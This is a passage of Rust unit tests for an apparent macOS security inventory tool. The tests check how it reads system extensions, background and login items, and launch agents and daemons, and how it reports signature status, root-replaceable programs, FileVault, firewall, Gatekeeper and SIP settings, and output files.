        assert_eq!(
            line["system_extension"],
            json!({
                "identifier": "com.example.agent",
                "team": "ABCDE12345",
                "state": "activated_enabled",
                "categories": ["com.apple.system_extension.endpoint_security"],
            })
        );
        // Only an enabled extension runs.
        assert!(item.run_at_load && !items[1].run_at_load);
        // With no staged copy, the app's bundle is checked; here it is gone.
        let program = items[1].program.as_ref().unwrap();
        assert_eq!(program.path, gone);
        assert_eq!(program.signature, Signature::Missing);

        // Its state keys its issue: one the user has not allowed yet is another once allowed.
        let mut allowed = system_extensions(&mut inventory, &db, &Checker::new(&Cancel::new()));
        let waiting = allowed[1].identity();
        allowed[1].system_extension.as_mut().unwrap().state = Some("activated_enabled".into());
        assert_ne!(allowed[1].identity(), waiting);
        assert!(
            !items[0].identity().contains("login_items"),
            "the extension's identity is its own"
        );

        // An update stages the same program under a new UUID: the key holds, unless the
        // program itself changes.
        let restaged = tmp.path().join("staged-2/x.systemextension");
        app(&restaged, "x");
        let url = format!("file://{}/", restaged.display());
        let update = [record(origin.to_str().unwrap(), &url, "activated_enabled")];
        fs::write(&db, database(&update)).unwrap();
        let updated = system_extensions(&mut inventory, &db, &Checker::new(&Cancel::new()));
        assert_eq!(updated[0].identity(), items[0].identity());
        fs::write(restaged.join("Contents/MacOS/x"), "#!/bin/sh\nexit 1\n").unwrap();
        let changed = system_extensions(&mut inventory, &db, &Checker::new(&Cancel::new()));
        assert_ne!(changed[0].identity(), items[0].identity());

        // A database that does not parse marks the extensions unchecked.
        fs::write(&db, "not a plist").unwrap();
        let mut inventory = Inventory::default();
        assert!(system_extensions(&mut inventory, &db, &Checker::new(&Cancel::new())).is_empty());
        assert!(
            inventory
                .failed
                .contains(&InventorySource::SystemExtensions)
        );

        // A cancelled read stops before the next extension and counts as not checked.
        fs::write(&db, database(&records)).unwrap();
        let cancel = Cancel::new();
        cancel.cancel();
        let mut inventory = Inventory::default();
        assert!(system_extensions(&mut inventory, &db, &Checker::new(&cancel)).is_empty());
        assert!(
            inventory
                .failed
                .contains(&InventorySource::SystemExtensions)
        );
    }

    #[test]
    fn what_apps_registered_is_read_with_its_program_and_switches() {
        use background::tests::Archiver;
        use background::tests::Record;

        let tmp = tempfile::tempdir().unwrap();
        let outer = tmp.path().join("Outer App.app");
        app(&outer, "Outer");
        let helper = outer.join("Contents/Library/LoginItems/Helper.app");
        app(&helper, "Helper");
        let agents = outer.join("Contents/Library/LaunchAgents");
        fs::create_dir_all(&agents).unwrap();
        let body = "<key>Label</key><string>com.example.agent</string>\
             <key>BundleProgram</key><string>Contents/MacOS/Outer</string>\
             <key>ProgramArguments</key><array/>";
        plist(&agents, "com.example.agent.plist", body);
        let broken = tmp.path().join("Broken.app");
        fs::create_dir_all(broken.join("Contents")).unwrap();

        let url = |path: &Path| format!("file://{}/", path.display()).replace(' ', "%20");
        let (outer_url, broken_url) = (url(&outer), url(&broken));
        let gone_url = url(&tmp.path().join("Gone.app"));
        let record = |bits, identifier, url: Option<&'static str>| Record {
            bits,
            disposition: 0b11,
            identifier,
            name: Some("Recorded"),
            url,
            container: Some("2.outer"),
        };
        let records = [
            Record {
                disposition: 0b10,
                container: None,
                url: Some(&outer_url),
                ..record(0x2, "2.outer", None)
            },
            record(
                0x4,
                "4.helper",
                Some("Contents/Library/LoginItems/Helper.app"),
            ),
            Record {
                disposition: 0b01,
                ..record(
                    0x8,
                    "8.agent",
                    Some("Contents/Library/LaunchAgents/com.example.agent.plist"),
                )
            },
            Record {
                container: None,
                url: Some(&gone_url),
                ..record(0x2, "2.gone", None)
            },
            Record {
                container: None,
                url: Some(&broken_url),
                ..record(0x2, "2.broken", None)
            },
        ];
        let folder = tmp.path().join("btm");
        fs::create_dir(&folder).unwrap();
        let archive = Archiver::user_file(&records);
        background::tests::write(&folder.join("BackgroundItems-v18-a.btm"), &archive);
        // The same records for another user give each item once.
        background::tests::write(&folder.join("BackgroundItems-v18-b.btm"), &archive);

        let mut inventory = Inventory::default();
        let items = background_items(&mut inventory, &folder, &Checker::new(&Cancel::new()));
        assert!(inventory.problems.is_empty(), "{:?}", inventory.problems);
        let [login, agent, gone, unread] = &items[..] else {
            panic!("four items: {items:#?}");
        };

        assert_eq!(login.kind, ItemKind::LoginItem);
        assert_eq!(login.path, helper.to_str().unwrap());
        let program = login.program.as_ref().unwrap();
        assert_eq!(program.path, helper.join("Contents/MacOS/Helper"));
        assert!(matches!(program.signature, Signature::Unsigned { .. }));
        assert!(login.run_at_load);
        assert_eq!(login.label.as_deref(), Some("Recorded"));

        assert_eq!(agent.kind, ItemKind::AppLaunchAgent);
        assert_eq!(agent.label.as_deref(), Some("com.example.agent"));
        let program = agent.program.as_ref().unwrap();
        assert_eq!(
            program.path,
            outer.join("Contents/MacOS/Outer"),
            "BundleProgram"
        );
        let line = serde_json::to_string(agent).unwrap();
        assert!(
            line.contains(r#""login_items":{"enabled":true,"allowed":false}"#),
            "{line}"
        );

        assert_eq!(gone.kind, ItemKind::OpenAtLogin);
        let program = gone.program.as_ref().unwrap();
        assert_eq!(program.path, tmp.path().join("Gone.app"));
        assert_eq!(program.signature, Signature::Missing);

        assert_eq!(unread.path, broken.to_str().unwrap());
        let error = unread.error.as_deref().unwrap();
        assert!(error.starts_with("cannot read its Info.plist"), "{error}");
        assert!(unread.login_items.is_some());
    }

    #[test]
    fn a_file_that_opens_at_login_is_its_own_program() {
        let tmp = tempfile::tempdir().unwrap();
        let script = tmp.path().join("start.sh");
        fs::write(&script, "#!/bin/sh\n").unwrap();
        let mut failures = Vec::new();
        let item = bundle_item(
            ItemKind::OpenAtLogin,
            &script,
            &Checker::new(&Cancel::new()),
            &mut failures,
        );
        assert!(failures.is_empty(), "{failures:?}");
        assert_eq!(item.error, None);
        let program = item.program.unwrap();
        assert_eq!(program.path, script);
        assert!(matches!(program.signature, Signature::Unsigned { .. }));
    }

    #[test]
    fn the_same_record_for_several_users_is_one_item() {
        use background::tests::Archiver;
        use background::tests::Record;

        let tmp = tempfile::tempdir().unwrap();
        let app = tmp.path().join("A.app");
        let url = format!("file://{}/", app.display());
        let record = |disposition, identifier, url| Record {
            bits: 0x2,
            disposition,
            identifier,
            name: None,
            url,
            container: None,
        };
        let folder = tmp.path().join("btm");
        fs::create_dir(&folder).unwrap();
        // It runs for the second user only, which is what counts. A login item (kept whatever
        // its switches, unlike an app) is enabled for one user and allowed for the other, so it
        // runs for neither, and the first is kept.
        let other = tmp.path().join("B.app");
        let other_url = format!("file://{}/", other.display());
        let helper = |disposition| Record {
            bits: 0x4,
            ..record(disposition, "4.b", Some(other_url.as_str()))
        };
        // The same unplaced record for both users is one item too, merged the same way.
        let unplaced = |disposition| Record {
            bits: 0x4,
            ..record(disposition, "4.x", None)
        };
        let first = [
            record(0b01, "2.a", Some(url.as_str())),
            helper(0b01),
            unplaced(0b01),
        ];
        let second = [
            record(0b11, "2.a", Some(url.as_str())),
            helper(0b10),
            unplaced(0b11),
            Record {
                bits: 0x4,
                ..record(0b11, "4.y", None)
            },
        ];
        let write = |name: &str, records: &[Record<'_>]| {
            let path = folder.join(name);
            background::tests::write(&path, &Archiver::user_file(records));
        };
        write("BackgroundItems-v18-a.btm", &first);
        write("BackgroundItems-v18-b.btm", &second);

        let mut inventory = Inventory::default();
        let items = background_items(&mut inventory, &folder, &Checker::new(&Cancel::new()));
        let shown: Vec<(&str, bool, bool)> = items
            .iter()
            .map(|item| {
                let switches = item.login_items.unwrap();
                (item.path.as_str(), switches.enabled, switches.allowed)
            })
            .collect();
        assert_eq!(
            shown,
            [
                (app.to_str().unwrap(), true, true),
                (other.to_str().unwrap(), true, false),
                ("(unplaced) 4.x: (no location)", true, true),
                ("(unplaced) 4.y: (no location)", true, true),
            ]
        );
    }

    #[test]
    fn an_app_whose_executable_cannot_be_found_is_kept_with_why() {
        let tmp = tempfile::tempdir().unwrap();
        let info = |name: &str, body: &str| {
            let contents = tmp.path().join(name).join("Contents");
            fs::create_dir_all(&contents).unwrap();
            fs::write(contents.join("Info.plist"), body).unwrap();
            tmp.path().join(name)
        };
        let error = |bundle: &Path| {
            let mut failures = Vec::new();
            let item = bundle_item(
                ItemKind::LoginItem,
                bundle,
                &Checker::new(&Cancel::new()),
                &mut failures,
            );
            assert!(failures.is_empty(), "{failures:?}");
            item.error.unwrap_or_default()
        };

        let up = info(
            "Up.app",
            &plist_text("<key>CFBundleExecutable</key><string>../../x</string>"),
        );
        assert!(error(&up).ends_with("\"../../x\", which is not in the bundle"));
        let absolute = info(
            "Abs.app",
            &plist_text("<key>CFBundleExecutable</key><string>/bin/ls</string>"),
        );
        assert!(error(&absolute).contains("\"/bin/ls\", which is not in the bundle"));
        let unnamed = info("None.app", &plist_text(""));
        assert_eq!(
            error(&unnamed),
            "its Info.plist names no CFBundleExecutable"
        );

        // Exactly the limit is read; one byte more is not.
        let text = plist_text("<key>CFBundleExecutable</key><string>A</string>");
        let limit = usize::try_from(PLIST_LIMIT).unwrap();
        let padded = format!(
            "{text}<!-- {} -->",
            " ".repeat(limit - text.len() - "<!--  -->".len())
        );
        let at_limit = info("Limit.app", &padded);
        assert_eq!(error(&at_limit), "");
        let over = info("Over.app", &format!("{padded}\n"));
        let limit_error = format!("its Info.plist is more than the {PLIST_LIMIT} bytes read");
        assert_eq!(error(&over), limit_error);

        // A bundle path through a file is not "not there".
        let file = tmp.path().join("file");
        fs::write(&file, "").unwrap();
        assert!(error(&file.join("B.app")).starts_with("cannot read the bundle"));
    }

    #[test]
    fn a_bundle_program_that_leaves_the_app_is_not_checked() {
        let tmp = tempfile::tempdir().unwrap();
        let agents = tmp.path().join("A.app/Contents/Library/LaunchAgents");
        fs::create_dir_all(&agents).unwrap();
        let path = plist(
            &agents,
            "a.plist",
            "<key>BundleProgram</key><string>/bin/ls</string>",
        );
        let program = read(ItemKind::AppLaunchAgent, &path).program.unwrap();
        assert_eq!(program.path, Path::new("/bin/ls"));
        assert!(
            matches!(program.signature, Signature::Unreadable { ref detail, .. }
                if detail.contains("not a path inside the app")),
            "{:?}",
            program.signature
        );
    }

    #[test]
    fn only_what_runs_as_root_is_marked_replaceable() {
        let me = Account::current(&Cancel::new()).unwrap().unwrap();
        let tmp = tempfile::tempdir().unwrap();
        let mine = tmp.path().join("run");
        fs::write(&mine, "").unwrap();
        let job = |kind, user: &str| {
            let user = match user {
                "" => String::new(),
                name => format!("<key>UserName</key><string>{name}</string>"),
            };
            let body = format!(
                "<key>ProgramArguments</key><array><string>/bin/sh</string>\
                 <string>{}</string></array>{user}",
                mine.display()
            );
            let name = format!("{}.plist", tmp.path().read_dir().unwrap().count());
            read(kind, &plist(tmp.path(), &name, &body))
        };
        let mut items = [
            job(ItemKind::LaunchDaemon, ""),
            job(ItemKind::AppLaunchDaemon, "root"),
            job(ItemKind::LaunchDaemon, "nobody"),
            job(ItemKind::LaunchAgent, ""),
        ];
        let before: Vec<String> = items.iter().map(Item::identity).collect();
        mark_replaceable(&mut items, &me);

        let marked: Vec<(bool, bool)> = items
            .iter()
            .map(|item| {
                (
                    item.program.as_ref().unwrap().replaceable,
                    item.scripts[0].replaceable,
                )
            })
            .collect();
        // `/bin/sh` is the system's; the script is this user's.
        assert_eq!(
            marked,
            [(false, true), (false, true), (false, false), (false, false)]
        );
        let line = serde_json::to_string(&items[0]).unwrap();
        assert!(line.contains(r#""replaceable":true"#), "{line}");
        assert_ne!(
            items[0].identity(),
            before[0],
            "a new way to root is a new issue"
        );
        assert_eq!(
            items[3].identity(),
            before[3],
            "unmarked items keep their keys"
        );
    }

    #[test]
    fn what_the_account_decides_is_known_by_its_path() {
        assert!(needs_account("/usr/lib/cron/tabs/me"));
        assert!(
            !needs_account("/Library/LaunchDaemons/a.plist"),
            "read without it"
        );
        assert!(!needs_account("/etc/zshrc"));
        assert!(!needs_account("/usr/lib/cron/tabsx/me"));
    }

    #[test]
    fn a_launch_folder_item_keeps_its_identity_and_a_registered_one_its_switches() {
        let tmp = tempfile::tempdir().unwrap();
        let path = plist(
            tmp.path(),
            "a.plist",
            "<key>Program</key><string>/bin/ls</string>",
        );
        let mut item = read(ItemKind::LaunchAgent, &path);
        // Only an item from the records has switches, so the identities of the folders' items,
        // and the dismissals they key, are as they were before the records were read.
        assert_eq!(
            item.identity(),
            r#"{"arguments":[],"disabled":false,"environment":{},"program":["/bin/ls","apple"],"#
                .to_owned()
                + r#""run_at_load":false,"scripts":[],"unread":null,"user_name":null}"#
        );

        let on = |enabled, allowed| Some(background::Switches { enabled, allowed });
        item.login_items = on(true, true);
        let allowed = item.identity();
        item.login_items = on(true, false);
        assert_ne!(item.identity(), allowed, "turned off in Login Items");
    }

    #[test]
    fn a_bundle_program_counts_only_inside_an_app() {
        let tmp = tempfile::tempdir().unwrap();
        let agents = tmp.path().join("A.app/Contents/Library/LaunchAgents");
        fs::create_dir_all(&agents).unwrap();
        let body = "<key>BundleProgram</key><string>Contents/MacOS/A</string>\
             <key>Program</key><string>/bin/ls</string>";
        let path = plist(&agents, "a.plist", body);

        let registered = read(ItemKind::AppLaunchAgent, &path);
        let program = registered.program.unwrap().path;
        assert_eq!(program, tmp.path().join("A.app/Contents/MacOS/A"));
        // launchd ignores `BundleProgram` in a launch folder's property list.
        let folder = read(ItemKind::LaunchAgent, &path);
        assert_eq!(folder.program.unwrap().path, Path::new("/bin/ls"));

        assert_eq!(
            app_of(Path::new("/A.app/Contents/Library/LaunchAgents/a.plist")),
            Some(Path::new("/A.app"))
        );
        assert_eq!(
            app_of(Path::new("/A.app/Library/LaunchAgents/a.plist")),
            None
        );
    }

    #[test]
    fn this_macs_settings_and_items_are_read() {
        // macOS ships every settings tool, so each one answers on any Mac, CI's included.
        let mut inventory = Inventory::default();
        let settings = posture(&mut inventory, &Cancel::new());
        let keys: Vec<&str> = settings.keys().copied().collect();
        assert_eq!(
            keys,
            [
                "filevault",
                "firewall",
                "gatekeeper",
                "system_integrity_protection"
            ]
        );
        assert!(
            settings.values().all(|state| !state.is_empty()),
            "{settings:?}"
        );
        assert!(inventory.problems.is_empty(), "{:?}", inventory.problems);

        // No test of this crate sets `VIGIL_TEST_LAUNCH_ROOT`, so this reads the real folders.
        assert_eq!(system_root(), Path::new("/"));
        let mut inventory = Inventory::default();
        let host = collect(&mut inventory, &Cancel::new());
        // macOS 27.2's layout reads, where this process has Full Disk Access; elsewhere the
        // folder is a note, and no failure.
        assert!(
            !inventory.failed.contains(&InventorySource::BackgroundItems),
            "{:?}",
            inventory.problems
        );
        let noted = inventory
            .problems
            .iter()
            .any(|e| matches!(e, InventoryError::FullDiskAccess { .. }));
        assert_eq!(noted, needs_full_disk_access());
        assert_eq!(host.settings.len(), POSTURE.len());
        assert_eq!(host.files.len(), 4);
        assert!(
            !inventory.failed.contains(&InventorySource::KeyboardAccess),
            "{:?}",
            inventory.problems
        );
        assert!(host.files[0].1.contains("system_integrity_protection"));
    }

    #[test]
    fn host_files_and_keys_come_from_what_was_read() {
        let tmp = tempfile::tempdir().unwrap();
        let path = plist(tmp.path(), "a.plist", "");
        let item = read(ItemKind::LaunchAgent, &path);
        let identity = item.identity();
        let settings = BTreeMap::from([("filevault", "FileVault is On.".to_owned())]);
        let support = tmp.path().join("support");
        browsers::tests::chromium(
            &support.join("Chromium/Default"),
            &json!({"a": {"location": 1, "path": "a/1"}}),
        );
        let mut inventory = Inventory::default();
        let browsers = browsers::collect(&mut inventory, &support);
        let extension = browsers[0].path.clone();
        let host = Host::new(&settings, &[item], &[], &browsers, &[], &[]);

        assert_eq!(host.settings, ["filevault"]);
        assert_eq!(host.items[path.to_str().unwrap()], identity);
        let names: Vec<&str> = host.files.iter().map(|(n, _)| n.as_str()).collect();
        assert_eq!(
            names,
            [
                "mac/settings.json",
                "mac/persistence.jsonl",
                "mac/dylibs.jsonl",
                "mac/keyboard.jsonl",
            ]
        );
        assert_eq!(host.files[2].1, "", "no program to list");
        assert_eq!(host.files[3].1, "", "no program can read the keyboard");
        assert!(host.files[0].1.contains("FileVault is On."));
        assert_eq!(host.files[1].1.lines().count(), 2);
        assert!(host.files[1].1.contains(r#""kind":"browser_extension""#));
        assert_eq!(host.items[&extension], browsers[0].identity());
    }
}
